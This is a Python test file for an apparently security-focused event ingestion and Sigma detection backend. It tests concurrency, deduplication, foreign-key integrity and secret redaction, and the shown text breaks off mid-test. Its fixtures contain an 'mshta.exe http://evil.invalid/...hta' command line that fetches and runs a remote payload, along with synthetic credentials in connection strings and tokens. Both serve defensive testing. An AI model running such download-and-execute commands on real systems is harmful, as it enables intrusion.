"""
AutoSOC Day 41 Tests — Concurrency, Failure Isolation & Security Hardening

Exercises real PostgreSQL, Redis, Kafka, and ASGI concurrency boundaries across:
  1. Concurrent Sigma detection persistence & `uq_detection_results_event_detector`
     savepoint resolution (HTTP workers, Kafka workers, HTTP+Kafka cross-path races,
     and concurrent independent events).
  2. Concurrent duplicate `ingestion_id`, duplicate `raw_hash`, and concurrent partial
     detection rollback isolation without corrupting raw/normalized persistence.
  3. Foreign-key `ON DELETE RESTRICT` integrity (`fk_detection_results_norm_row` and
     `fk_detection_results_source_event`) including concurrent detection write races.
  4. Concurrent secret & internal-path redaction across logs, exception handlers,
     HTTP ingestion/API responses, Kafka warnings, and Sigma diagnostics.
  5. Concurrent Kafka ingestion burst isolation, DLQ routing, and offset commit invariants.
  6. Docker Compose readiness audit, single-dependency unavailability degradation (`/ready`),
     fail-open ingestion, and recovery verification.
  7. Runtime disabled-by-default safety preservation (`SIGMA_DETECTION_ENABLED=False`).
"""

import asyncio
from datetime import datetime, timedelta, timezone
import json
import logging
from pathlib import Path
import sys
from typing import Any, Dict, List, Optional
from uuid import uuid4

from fastapi.testclient import TestClient
import httpx
import pytest
from sqlalchemy import delete, func, select, text
from sqlalchemy.exc import IntegrityError
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool
import yaml

BACKEND_ROOT = Path(__file__).resolve().parents[1]
REPO_ROOT = BACKEND_ROOT.parent
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from main import create_app  # noqa: E402
from app.api.v1.endpoints.events import get_ingestion_service  # noqa: E402
from app.core.config import Settings, settings  # noqa: E402
from app.core.logging import sanitize_log_text, setup_logging  # noqa: E402
from app.db.session import (  # noqa: E402
    _init_db_schema,
    close_db,
    engine as global_db_engine,
    get_db,
)
from app.detection.models import DetectionResultRecord  # noqa: E402
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    to_detection_result_dto,
)
from app.detection.results_repository import (  # noqa: E402
    DetectionResultPersistenceError,
    persist_detection_result,
    query_detection_results,
)
from app.detection.sigma_config import DEFAULT_RULES_DIR, SigmaConfig  # noqa: E402
from app.detection.sigma_factory import (  # noqa: E402
    create_sigma_engine_bundle,
    resolve_safe_runtime_detection_hook,
)
from app.detection.sigma_pipeline import load_sigma_rules_from_directory  # noqa: E402
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge, kafka_ingestion_bridge  # noqa: E402
from app.events.kafka_contract import KafkaTopic  # noqa: E402
from app.events.models import EventEnrichment, NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.repository import persist_normalized_event  # noqa: E402
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService, build_raw_hash_dedup_key  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day36_detection_results_foundation import InMemoryDetectionResultsSession  # noqa: E402

_LIVE_SENSOR_PREFIX = "day41-dj-live-"
_COMPOSE_PATH = REPO_ROOT / "docker-compose.yml"


def _recent_utc_iso(offset_seconds: int = 0) -> str:
    dt = datetime.now(timezone.utc) - timedelta(minutes=2) + timedelta(seconds=offset_seconds)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _make_dual_match_sysmon_envelope(
    sensor_tag: str,
    *,
    pid: int = 4100,
    ingestion_id: Optional[str] = None,
    extra_cmd: str = "",
) -> Dict[str, Any]:
    """Build valid Sysmon event triggering both T1218 (mshta) and T1055 (WINWORD->mshta)."""
    event_ts = _recent_utc_iso(0)
    ingest_ts = _recent_utc_iso(1)
    cmd = f"mshta.exe http://evil.invalid/day41_{pid}.hta {extra_cmd}".strip()
    raw_xml = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        f"<EventRecordID>{pid}</EventRecordID><TimeCreated SystemTime='{event_ts}'/>"
        f"<Computer>wkst-day41-{pid}.corp.local</Computer></System><EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        "<Data Name='Image'>C:\\Windows\\System32\\mshta.exe</Data>"
        f"<Data Name='CommandLine'>{cmd}</Data>"
        "<Data Name='ParentImage'>C:\\Program Files\\Microsoft Office\\Office16\\WINWORD.EXE</Data>"
        f"<Data Name='ProcessId'>{pid}</Data>"
        "<Data Name='ParentProcessId'>1040</Data>"
        "</EventData></Event>"
    )
    return {
        "ingestion_id": ingestion_id or str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": sensor_tag,
        "ingest_time": ingest_ts,
        "raw_hash": compute_raw_hash(raw_xml),
        "raw_payload": raw_xml,
    }


def _make_benign_suricata_envelope(sensor_tag: str, seq: int = 1) -> Dict[str, Any]:
    event_ts = _recent_utc_iso(0)
    ingest_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "timestamp": event_ts,
            "event_type": "alert",
            "host": f"sur-day41-{seq}",
            "src_ip": f"10.0.41.{(seq % 200) + 1}",
            "dest_ip": "93.184.216.34",
            "alert": {"severity": 1, "signature": f"Day41 Benign Flow {seq}"},
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "suricata",
        "sensor_id": sensor_tag,
        "ingest_time": ingest_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


async def _ensure_pg_ready_or_skip() -> str:
    pg_uri = settings.async_database_uri
    if not pg_uri.startswith("postgresql+asyncpg://"):
        pytest.skip(f"PostgreSQL backend not active: {pg_uri}")
    try:
        global_db_engine.sync_engine.dispose(close=False)
        try:
            await asyncio.wait_for(_init_db_schema(), timeout=15.0)
        finally:
            await close_db()
            await global_db_engine.dispose()
    except Exception as exc:
        pytest.skip(f"Live PostgreSQL unavailable for Day 41 concurrency test: {exc}")
    return pg_uri


async def _cleanup_day41_pg(pg_fac: async_sessionmaker[AsyncSession]) -> None:
    async with pg_fac() as s:
        subq_ev = select(NormalizedEvent.event_id).where(
            NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        await s.execute(
            delete(DetectionResultRecord).where(
                DetectionResultRecord.source_event_id.in_(subq_ev)
            )
        )
        subq_ing = select(RawEventEnvelope.ingestion_id).where(
            RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        await s.execute(
            delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_ing))
        )
        await s.execute(
            delete(NormalizedEvent).where(
                NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.execute(
            delete(RawEventEnvelope).where(
                RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.commit()


def _make_pg_app(pg_fac: async_sessionmaker[AsyncSession]) -> Any:
    app = create_app()

    async def _override_pg():
        async with pg_fac() as s:
            yield s

    app.dependency_overrides[get_db] = _override_pg
    return app


def test_day41_pg_concurrent_detection_persistence_and_uq_constraint(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Verify live PostgreSQL `uq_detection_results_event_detector` under concurrent bursts:
      1. 8 concurrent worker evaluations of the SAME multi-rule NormalizedEvent.
      2. 8 concurrent HTTP + Kafka worker evaluations racing the SAME NormalizedEvent.
      3. 12 independent events ingested concurrently across HTTP (8) and Kafka (4).
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        # Also validate expire_on_commit=True session compatibility during concurrent dedup refresh
        pg_expiring_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=True, autoflush=False
        )
        await _cleanup_day41_pg(pg_fac)
        try:
            bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
            assert bundle.pipeline_service is not None
            expected_rules = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
            assert expected_rules.issue_count == 0
            assert bundle.loaded_rule_count >= 40
            assert bundle.loaded_rule_count == expected_rules.loaded_count
            pipeline_svc = bundle.pipeline_service
            norm_svc = NormalizationService()
            ing_svc = IngestionService(dedup_cache=None)

            # 1. Persist one dual-match NormalizedEvent, then race 8 concurrent worker sessions
            seed_env = _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}race-1", pid=4101)
            async with pg_fac() as s:
                ing_resp = await ing_svc.ingest_envelope(
                    s,
                    seed_env,
                    normalization_service=norm_svc,
                    detection_hook=None,
                )
                assert ing_resp.normalization_status == "normalized"
                assert ing_resp.event_id is not None
                target_event_id = ing_resp.event_id
                target_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == target_event_id)
                )
                assert target_norm is not None

            async def _worker_eval(use_expiring: bool) -> Dict[str, Any]:
                factory = pg_expiring_fac if use_expiring else pg_fac
                async with factory() as ws:
                    res = await pipeline_svc.process_normalized_event(ws, target_norm)
                    # Touch DTO fields inside active session to verify zero MissingGreenlet issues
                    for dto in res["results"]:
                        assert dto.detection_id
                        assert dto.detector_id
                    return res

            race_outcomes = await asyncio.gather(
                *[_worker_eval(idx % 2 == 1) for idx in range(8)],
                return_exceptions=True,
            )
            exceptions_1 = [r for r in race_outcomes if isinstance(r, BaseException)]
            assert exceptions_1 == []
            total_created_1 = sum(r["created"] for r in race_outcomes if isinstance(r, dict))
            total_dedup_1 = sum(r["deduplicated"] for r in race_outcomes if isinstance(r, dict))

            async with pg_fac() as s:
                rows_1, stored_total = await query_detection_results(
                    s, source_event_id=target_event_id
                )
            assert stored_total == 2  # T1218 + T1055
            assert total_created_1 == 2
            assert total_dedup_1 == (8 - 1) * 2
            assert len({(r.source_event_id, r.detector_type, r.detector_id, r.detector_version) for r in rows_1}) == 2
            print(
                f"[DAY41-METRICS] same_event_workers attempted=8 rule_evals={len(race_outcomes)*2} "
                f"created={total_created_1} deduplicated={total_dedup_1} exceptions={len(exceptions_1)} stored_rows={stored_total}"
            )

            # 2. Simulate concurrent HTTP + Kafka workers racing SAME fresh NormalizedEvent
            cross_env = _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}cross", pid=4102)
            async with pg_fac() as s:
                cross_resp = await ing_svc.ingest_envelope(
                    s,
                    cross_env,
                    normalization_service=norm_svc,
                    detection_hook=None,
                )
                assert cross_resp.event_id is not None
                cross_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == cross_resp.event_id)
                )
                assert cross_norm is not None

            async def _http_style_worker() -> Dict[str, Any]:
                async with pg_fac() as ws:
                    return await pipeline_svc.process_normalized_event(ws, cross_norm)

            async def _kafka_style_worker() -> Dict[str, Any]:
                async with pg_fac() as ws:
                    return await pipeline_svc.process_normalized_event(ws, cross_norm)

            cross_outcomes = await asyncio.gather(
                *([_http_style_worker() for _ in range(4)] + [_kafka_style_worker() for _ in range(4)]),
                return_exceptions=True,
            )
            assert all(not isinstance(x, BaseException) for x in cross_outcomes)
            cross_created = sum(x["created"] for x in cross_outcomes)
            cross_dedup = sum(x["deduplicated"] for x in cross_outcomes)
            assert cross_created == 2
            assert cross_dedup == (8 - 1) * 2
            async with pg_fac() as s:
                rows_cross, total_cross = await query_detection_results(
                    s, source_event_id=cross_resp.event_id
                )
                assert total_cross == 2 and len(rows_cross) == 2
            print(
                f"[DAY41-METRICS] cross_path_http_kafka attempted=8 created={cross_created} "
                f"deduplicated={cross_dedup} exceptions=0 stored_rows={total_cross}"
            )

            # 3. Concurrent independent events: 8 HTTP requests + 4 Kafka bridge deliveries
            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
            app = _make_pg_app(pg_fac)
            app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                dedup_cache=None
            )
            http_envelopes = [
                _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}ind-http", pid=4200 + idx)
                for idx in range(8)
            ]
            kafka_envelopes = [
                _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}ind-kafka", pid=4300 + idx)
                for idx in range(4)
            ]

            bridge = KafkaIngestionBridge(
                kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
                ingestion_service=IngestionService(dedup_cache=None),
                normalization_service=norm_svc,
                detection_hook=pipeline_svc,
                session_factory=pg_fac,
            )
            consumer = FakeKafkaConsumer()

            async with pg_fac() as s:
                before_det_count = int(
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id.in_(
                                select(NormalizedEvent.event_id).where(
                                    NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}ind-%")
                                )
                            )
                        )
                    )
                    or 0
                )
                assert before_det_count == 0

            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), base_url="http://testserver"
            ) as ac:
                http_tasks = [
                    ac.post("/api/v1/events/ingest", json=env) for env in http_envelopes
                ]
                kafka_tasks = [
                    bridge.process_message(
                        FakeKafkaMessage(
                            topic=KafkaTopic.RAW_SYSMON.value,
                            value=json.dumps(env).encode("utf-8"),
                        ),
                        consumer=consumer,
                    )
                    for env in kafka_envelopes
                ]
                all_results = await asyncio.gather(
                    *(http_tasks + kafka_tasks), return_exceptions=True
                )

            http_resps = all_results[:8]
            kafka_resps = all_results[8:]
            assert all(not isinstance(r, BaseException) and r.status_code == 201 for r in http_resps)
            assert all(
                not isinstance(r, BaseException) and r.outcome == "persisted" and r.committed is True
                for r in kafka_resps
            )
            assert len(consumer.committed_messages) == 4

            async with pg_fac() as s:
                ind_norm_count = int(
                    await s.scalar(
                        select(func.count(NormalizedEvent.id)).where(
                            NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}ind-%")
                        )
                    )
                    or 0
                )
                ind_det_count = int(
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id.in_(
                                select(NormalizedEvent.event_id).where(
                                    NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}ind-%")
                                )
                            )
                        )
                    )
                    or 0
                )
                assert ind_norm_count == 12
                assert ind_det_count == 12 * 2  # Each independent dual-match event persists 2 rules
                print(
                    f"[DAY41-METRICS] independent_http_kafka attempted=12 http_201={len(http_resps)} "
                    f"kafka_persisted={len(kafka_resps)} before_det={before_det_count} after_norm={ind_norm_count} after_det={ind_det_count}"
                )
        finally:
            await _cleanup_day41_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())


def test_day41_pg_concurrent_duplicates_and_rollback_isolation(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Verify concurrent duplicate ingestion IDs, concurrent duplicate raw hashes (with live Redis),
    and concurrent failing detection rollbacks alongside valid HTTP & Kafka operations.
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        live_redis = RedisService()
        await live_redis.connect()
        redis_keys: List[str] = []
        await _cleanup_day41_pg(pg_fac)
        try:
            monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
            app = _make_pg_app(pg_fac)
            app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                dedup_cache=live_redis
            )

            # 1. Concurrent identical ingestion_id HTTP burst (8 requests -> 1x 201, 7x 409)
            dup_id = str(uuid4())
            dup_id_env = _make_dual_match_sysmon_envelope(
                f"{_LIVE_SENSOR_PREFIX}dup-id", pid=4401, ingestion_id=dup_id
            )
            redis_keys.append(build_raw_hash_dedup_key(dup_id_env["raw_hash"]))
            if live_redis.client is not None:
                await live_redis.client.delete(redis_keys[-1])

            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), base_url="http://testserver"
            ) as ac:
                dup_id_resps = await asyncio.gather(
                    *[ac.post("/api/v1/events/ingest", json=dup_id_env) for _ in range(8)]
                )
            codes = sorted(r.status_code for r in dup_id_resps)
            assert codes == [201] + [409] * 7

            # Concurrent identical ingestion_id Kafka burst (6 messages)
            k_dup_id = str(uuid4())
            k_dup_env = _make_dual_match_sysmon_envelope(
                f"{_LIVE_SENSOR_PREFIX}k-dup-id", pid=4402, ingestion_id=k_dup_id
            )
            redis_keys.append(build_raw_hash_dedup_key(k_dup_env["raw_hash"]))
            if live_redis.client is not None:
                await live_redis.client.delete(redis_keys[-1])

            hook = resolve_safe_runtime_detection_hook(settings)
            assert hook is not None
            bridge = KafkaIngestionBridge(
                kafka=KafkaService(producer_factory=lambda _c: RecordingKafkaProducer()),
                ingestion_service=IngestionService(dedup_cache=live_redis),
                detection_hook=hook,
                session_factory=pg_fac,
            )
            consumer = FakeKafkaConsumer()
            k_dup_outcomes = await asyncio.gather(
                *[
                    bridge.process_message(
                        FakeKafkaMessage(
                            topic=KafkaTopic.RAW_SYSMON.value,
                            value=json.dumps(k_dup_env).encode("utf-8"),
                        ),
                        consumer=consumer,
                    )
                    for _ in range(6)
                ]
            )
            assert sum(1 for o in k_dup_outcomes if o.outcome == "persisted") == 1
            assert sum(1 for o in k_dup_outcomes if o.outcome == "duplicate_idempotent") == 5
            assert all(o.committed is True for o in k_dup_outcomes)

            async with pg_fac() as s:
                assert (
                    await s.scalar(
                        select(func.count(RawEventEnvelope.id)).where(
                            RawEventEnvelope.ingestion_id == dup_id
                        )
                    )
                    == 1
                )
                assert (
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.ingestion_id == k_dup_id
                        )
                    )
                    == 2
                )

            # 2. Concurrent distinct ingestion_ids sharing identical raw_hash (6 requests)
            base_raw_env = _make_dual_match_sysmon_envelope(
                f"{_LIVE_SENSOR_PREFIX}dup-hash", pid=4403
            )
            redis_keys.append(build_raw_hash_dedup_key(base_raw_env["raw_hash"]))
            if live_redis.client is not None:
                await live_redis.client.delete(redis_keys[-1])

            hash_payloads = [
                dict(base_raw_env, ingestion_id=str(uuid4())) for _ in range(6)
            ]
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), base_url="http://testserver"
            ) as ac:
                hash_resps = await asyncio.gather(
                    *[ac.post("/api/v1/events/ingest", json=p) for p in hash_payloads]
                )
            assert all(r.status_code == 201 for r in hash_resps)
            if await live_redis.check_health():
                assert sum(1 for r in hash_resps if r.json()["possible_duplicate"] is False) == 1
                assert sum(1 for r in hash_resps if r.json()["possible_duplicate"] is True) == 5

            async with pg_fac() as s:
                raw_hash_rows = int(
                    await s.scalar(
                        select(func.count(RawEventEnvelope.id)).where(
                            RawEventEnvelope.sensor_id == f"{_LIVE_SENSOR_PREFIX}dup-hash"
                        )
                    )
                    or 0
                )
                assert raw_hash_rows == 6
                if await live_redis.check_health():
                    hash_det_rows = int(
                        await s.scalar(
                            select(func.count(DetectionResultRecord.id)).where(
                                DetectionResultRecord.source_event_id.in_(
                                    select(NormalizedEvent.event_id).where(
                                        NormalizedEvent.sensor_id == f"{_LIVE_SENSOR_PREFIX}dup-hash"
                                    )
                                )
                            )
                        )
                        or 0
                    )
                    # Only the non-duplicate winner triggers detection results
                    assert hash_det_rows == 2

            # 3. Concurrent detection rollback isolation alongside healthy requests
            from app.detection.results_repository import (
                persist_detection_results_batch as real_persist_batch,
            )

            fail_marker = "day41-fail-marker"

            async def _selective_fail_persist(
                sess: AsyncSession, records: List[DetectionResultRecord]
            ) -> Any:
                if any(
                    fail_marker
                    in json.dumps(
                        [
                            r.matched_indicators,
                            r.evidence,
                            r.feature_snapshot,
                            r.explanation,
                        ],
                        default=str,
                    )
                    for r in records
                ):
                    raise DetectionResultPersistenceError("Simulated concurrent detection rollback")
                return await real_persist_batch(sess, records)

            monkeypatch.setattr(
                "app.detection.result_service.persist_detection_results_batch",
                _selective_fail_persist,
            )
            mixed_app = _make_pg_app(pg_fac)
            mixed_app.dependency_overrides[get_ingestion_service] = lambda: IngestionService(
                dedup_cache=None
            )
            mixed_envs = [
                _make_dual_match_sysmon_envelope(
                    f"{_LIVE_SENSOR_PREFIX}mixed",
                    pid=4500 + idx,
                    extra_cmd=(fail_marker if idx < 3 else "healthy"),
                )
                for idx in range(6)
            ]
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=mixed_app), base_url="http://testserver"
            ) as ac:
                mixed_resps = await asyncio.gather(
                    *[ac.post("/api/v1/events/ingest", json=p) for p in mixed_envs]
                )
            assert all(r.status_code == 201 for r in mixed_resps)
            assert all(r.json()["normalization_status"] == "normalized" for r in mixed_resps)

            failed_event_ids = {r.json()["event_id"] for r in mixed_resps[:3]}
            healthy_event_ids = {r.json()["event_id"] for r in mixed_resps[3:]}
            async with pg_fac() as s:
                assert (
                    await s.scalar(
                        select(func.count(NormalizedEvent.id)).where(
                            NormalizedEvent.sensor_id == f"{_LIVE_SENSOR_PREFIX}mixed"
                        )
                    )
                    == 6
                )
                assert (
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id.in_(failed_event_ids)
                        )
                    )
                    == 0
                )
                assert (
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id.in_(healthy_event_ids)
                        )
                    )
                    == 3 * 2
                )
                print(
                    f"[DAY41-METRICS] dup_and_rollback http_dup_id=201x1+409x7 "
                    f"kafka_dup_id=persistedx1+dup_idemp_x5 dup_raw_hash_possible_false=1/6 "
                    f"mixed_norm=6 mixed_failed_det=0 mixed_healthy_det=6"
                )
        finally:
            if live_redis.client is not None:
                for k in redis_keys:
                    try:
                        await live_redis.client.delete(k)
                    except Exception:
                        pass
            await live_redis.close()
            await _cleanup_day41_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())


def test_day41_pg_foreign_key_on_delete_restrict_and_concurrent_integrity() -> None:
    """
    Verify PostgreSQL ON DELETE RESTRICT on `detection_results` foreign keys
    (`fk_detection_results_norm_row` & `fk_detection_results_source_event`),
    safe deletion of unreferenced events, and zero orphans under concurrent writes.
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        await _cleanup_day41_pg(pg_fac)
        try:
            # 1. Verify PG catalog shows RESTRICT ('r') for both foreign keys on detection_results
            async with pg_fac() as s:
                fk_rows = (
                    await s.execute(
                        text(
                            "SELECT conname, confdeltype FROM pg_constraint "
                            "WHERE conrelid = 'detection_results'::regclass AND contype = 'f' "
                            "ORDER BY conname"
                        )
                    )
                ).all()
                fk_map = {
                    str(name): (
                        deltype.decode("ascii") if isinstance(deltype, (bytes, bytearray)) else str(deltype)
                    )
                    for name, deltype in fk_rows
                }
                assert fk_map.get("fk_detection_results_norm_row") == "r"
                assert fk_map.get("fk_detection_results_source_event") == "r"

            # 2. Persist two normalized events: one with detection result, one without
            bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
            assert bundle.pipeline_service is not None
            ing_svc = IngestionService(dedup_cache=None)
            norm_svc = NormalizationService()

            ev_with_det = _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}fk-det", pid=4601)
            ev_without_det = _make_benign_suricata_envelope(f"{_LIVE_SENSOR_PREFIX}fk-clean", seq=1)

            async with pg_fac() as s:
                r_det = await ing_svc.ingest_envelope(
                    s, ev_with_det, normalization_service=norm_svc, detection_hook=bundle.pipeline_service
                )
                r_clean = await ing_svc.ingest_envelope(
                    s, ev_without_det, normalization_service=norm_svc, detection_hook=bundle.pipeline_service
                )
                assert r_det.event_id and r_clean.event_id

            # Deleting referenced NormalizedEvent fails with IntegrityError (SQLSTATE 23503) and rolls back cleanly
            async with pg_fac() as s:
                with pytest.raises(IntegrityError) as fk_exc:
                    await s.execute(
                        delete(NormalizedEvent).where(NormalizedEvent.event_id == r_det.event_id)
                    )
                    await s.commit()
                orig = getattr(fk_exc.value, "orig", None)
                assert getattr(orig, "sqlstate", None) == "23503" or getattr(orig, "pgcode", None) == "23503"
                await s.rollback()

                assert (
                    await s.scalar(
                        select(NormalizedEvent.id).where(NormalizedEvent.event_id == r_det.event_id)
                    )
                    is not None
                )
                assert (
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id)).where(
                            DetectionResultRecord.source_event_id == r_det.event_id
                        )
                    )
                    == 2
                )

            # Deleting unreferenced NormalizedEvent succeeds cleanly
            async with pg_fac() as s:
                await s.execute(
                    delete(NormalizedEvent).where(NormalizedEvent.event_id == r_clean.event_id)
                )
                await s.commit()
                assert (
                    await s.scalar(
                        select(NormalizedEvent.id).where(NormalizedEvent.event_id == r_clean.event_id)
                    )
                    is None
                )

            # 3. Concurrent detection persistence vs NormalizedEvent deletion race
            ev_race = _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}fk-race", pid=4602)
            async with pg_fac() as s:
                r_race = await ing_svc.ingest_envelope(
                    s, ev_race, normalization_service=norm_svc, detection_hook=None
                )
                assert r_race.event_id is not None
                norm_race = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == r_race.event_id)
                )
                assert norm_race is not None

            async def _det_writer() -> str:
                try:
                    async with pg_fac() as ws:
                        await bundle.pipeline_service.process_normalized_event(ws, norm_race)
                    return "wrote"
                except DetectionResultPersistenceError:
                    # NormalizedEvent deleted concurrently before FK insert -> PostgreSQL 23503 blocked it
                    return "fk_blocked"

            async def _delete_attempt() -> str:
                async with pg_fac() as ds:
                    try:
                        await ds.execute(
                            delete(NormalizedEvent).where(NormalizedEvent.event_id == r_race.event_id)
                        )
                        await ds.commit()
                        return "deleted"
                    except IntegrityError:
                        await ds.rollback()
                        return "restricted"

            outcomes = await asyncio.gather(
                _det_writer(),
                _delete_attempt(),
                _det_writer(),
                _delete_attempt(),
            )
            assert all(o in ("wrote", "fk_blocked", "deleted", "restricted") for o in outcomes)

            # Zero orphan DetectionResultRecords permitted regardless of scheduling winner
            async with pg_fac() as s:
                orphan_count = int(
                    await s.scalar(
                        select(func.count(DetectionResultRecord.id))
                        .select_from(DetectionResultRecord)
                        .outerjoin(
                            NormalizedEvent,
                            DetectionResultRecord.source_event_id == NormalizedEvent.event_id,
                        )
                        .where(NormalizedEvent.id.is_(None))
                    )
                    or 0
                )
                assert orphan_count == 0
                print(
                    f"[DAY41-METRICS] fk_delete_race outcomes={outcomes} orphan_rows={orphan_count}"
                )
        finally:
            await _cleanup_day41_pg(pg_fac)
            await pg_engine.dispose()

    asyncio.run(_run())


def test_day41_secret_redaction_under_concurrent_load_logs_and_apis(
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    Verify deterministic secret & path redaction under concurrent failures across:
      - `sanitize_log_text` + `CorrelationContextFilter`
      - HTTP global 500 error responses & logs
      - Concurrent HTTP/Kafka detection API payloads + Sigma catalog diagnostics
    """
    caplog.set_level(logging.INFO, logger="autosoc")
    app_logger = setup_logging(log_level="INFO")

    synthetic_secrets = (
        "day41_bearer_tok_888",
        "day41_spaced_api_key",
        "day41AwsSecretKey99",
        "ghp_day41SyntheticGitHubTok12345678",
        "sk-day41SyntheticApiKey98765432",
        "day41_pg_secret_pw",
        "day41@pgpass",
        "day41_redis_pw",
        "day41_spaced_password",
        "day41passwd99",
        "day41pwd88",
    )
    noisy_exception_str = (
        "DB connect error postgresql+asyncpg://autosoc:day41_pg_secret_pw@pg:5432/autosoc_db "
        "alt=postgresql://u:day41@pgpass@db:5432/db redis=redis://:day41_redis_pw@redis:6379/0 "
        "Authorization: Bearer day41_bearer_tok_888 "
        "x-api-key=\"day41_spaced_api_key\" aws_secret_access_key=day41AwsSecretKey99 "
        "ghp=ghp_day41SyntheticGitHubTok12345678 token=sk-day41SyntheticApiKey98765432 "
        "password=\"day41_spaced_password\" passwd=day41passwd99 pwd=day41pwd88 "
        "[keep-diagnostic=uq_detection_results_event_detector type=OperationalError]"
    )

    cleaned = sanitize_log_text(noisy_exception_str, max_length=1024)
    for sec in synthetic_secrets:
        assert sec not in cleaned
    assert "[REDACTED]" in cleaned
    assert "uq_detection_results_event_detector" in cleaned
    assert "type=OperationalError" in cleaned

    # Emit concurrent log lines containing synthetic secrets and internal diagnostic strings
    async def _concurrent_logging_and_api_burst() -> None:
        def _log_burst(idx: int) -> None:
            app_logger.error(
                "Concurrent failure worker=%d: %s", idx, noisy_exception_str
            )

        await asyncio.gather(*[asyncio.to_thread(_log_burst, i) for i in range(10)])

    asyncio.run(_concurrent_logging_and_api_burst())

    mem_sess = InMemoryDetectionResultsSession()
    monkeypatch.setattr(settings, "SIGMA_DETECTION_ENABLED", True)
    app = create_app()

    async def _override_mem_db():
        yield mem_sess

    app.dependency_overrides[get_db] = _override_mem_db

    @app.get("/api/v1/_day41_secret_boom")
    async def _day41_secret_boom() -> None:
        raise RuntimeError(noisy_exception_str)

    async def _run_concurrent_http() -> None:
        secret_cmd = (
            "mshta.exe http://evil.invalid/day41.hta "
            "--password=\"day41_cmd_pw\" "
            "--api-key=day41_cmd_apikey "
            "Bearer day41_cmd_bearer"
        )
        envelopes = [
            _make_dual_match_sysmon_envelope(
                f"{_LIVE_SENSOR_PREFIX}sec", pid=4700 + i, extra_cmd=secret_cmd
            )
            for i in range(6)
        ]
        async with httpx.AsyncClient(
